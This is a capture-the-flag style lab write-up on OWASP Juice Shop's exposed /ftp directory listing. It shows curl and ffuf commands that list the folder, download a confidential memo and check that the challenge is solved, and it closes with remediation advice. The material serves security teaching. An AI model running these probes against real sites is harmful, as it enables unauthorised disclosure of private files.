# A02 — Security Misconfiguration

> An internal `/ftp` folder is left browsable, so backups, a password database and confidential memos are one `curl` away.

| | |
|---|---|
| **OWASP Top 10:2025** | A02 — Security Misconfiguration |
| **Juice Shop challenge(s)** | Confidential Document (⭐), and the exposed `/ftp` surface that feeds [A03](A03-software-supply-chain-failures.md) |
| **Vulnerability class** | Directory listing enabled / sensitive files in web root |
| **Tool used** | `curl` |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
Security Misconfiguration covers insecure defaults left in place: directory listing turned on, debug features enabled, sensitive files reachable from the web root. None of it is a "bug" in code — it's the deployment handing out things it shouldn't.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)). No authentication is needed for any step here — that's part of the problem.

## 3. Reconnaissance — how you find it
1. In the shop, the footer/"About" page and some links reference a path under **`/ftp`** (e.g. the Legal / Confidential document link points at `ftp/legal.md`).
2. That hints at a served static folder. The natural probe is to request the **directory itself**, not a file: `GET /ftp/`.
3. In a real engagement you'd also fuzz for it: `ffuf -u http://localhost:3000/FUZZ -w common.txt` would surface `ftp`.

## 4. Exploitation — step by step

### Step 1 — Ask for the directory root
```bash
curl -s http://localhost:3000/ftp/
```
Instead of `403 Forbidden`, the server returns an **HTML directory index** — directory browsing is enabled. That alone is the misconfiguration.

### Step 2 — Extract the file names
Pull just the links to see what's downloadable:
```bash
curl -s http://localhost:3000/ftp/ | grep -oE 'href="[^"]+"'
```
Output:
```
href="."
href="quarantine"
href="acquisitions.md"
href="announcement_encrypted.md"
href="coupons_2013.md.bak"
href="eastere.gg"
href="encrypt.pyc"
href="incident-support.kdbx"
href="legal.md"
href="package-lock.json.bak"
href="package.json.bak"
href="suspicious_errors.yml"
```
That's a trove: a **KeePass database** (`incident-support.kdbx`), **dependency backups** (`package.json.bak`, `package-lock.json.bak`), an **encrypted announcement**, old **coupon** data, and a confidential acquisitions memo.

### Step 3 — Download the confidential document
`acquisitions.md` has an allowed extension, so it downloads directly — no auth:
```bash
curl -s http://localhost:3000/ftp/acquisitions.md | head -20
```
Output (start):
```
# Planned Acquisition of the "Juicy Chat" Startup by the Owner of Juice Shop
...
Marketing will not sabotage this deal ... (confidential) ...
```
Retrieving this file solves the **Confidential Document** challenge.

### Step 4 — Note the files you *can't* get directly
`package.json.bak` and `coupons_2013.md.bak` end in `.bak`, which the download route blocks:
```bash
curl -s http://localhost:3000/ftp/package.json.bak
# -> "Only .md and .pdf files are allowed!" (403-style message)
```
Bypassing that filter with a **Poison Null Byte** is covered in [A03](A03-software-supply-chain-failures.md).

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"]=="Confidential Document"])'
# -> ['Confidential Document']
```

## Screenshot
![A02 — exposed /ftp directory listing over curl](../screenshots/a02-cli.png)

## 6. Root cause
The `/ftp` folder is mounted as a static directory with **directory listing enabled**, and sensitive artifacts (backups, secrets DB) were placed inside a web-reachable path. The only guard is a weak extension whitelist on downloads — which [A03](A03-software-supply-chain-failures.md) defeats.

## 7. Impact
Unauthenticated disclosure of internal/confidential files: business memos, a credential vault, and dependency manifests that enable supply-chain recon. No login required.

## 8. Remediation
- Disable directory listing (`autoindex off` / framework equivalent).
- Keep backups, secrets, and manifests **out of any web-served path**.
- Don't rely on an extension whitelist for access control; serve only an explicit allowlist of intended files.
- Review deployment defaults as part of a hardening checklist.

## References
- OWASP Top 10: A05/A02 Security Misconfiguration
- CWE-548: Exposure of Information Through Directory Listing
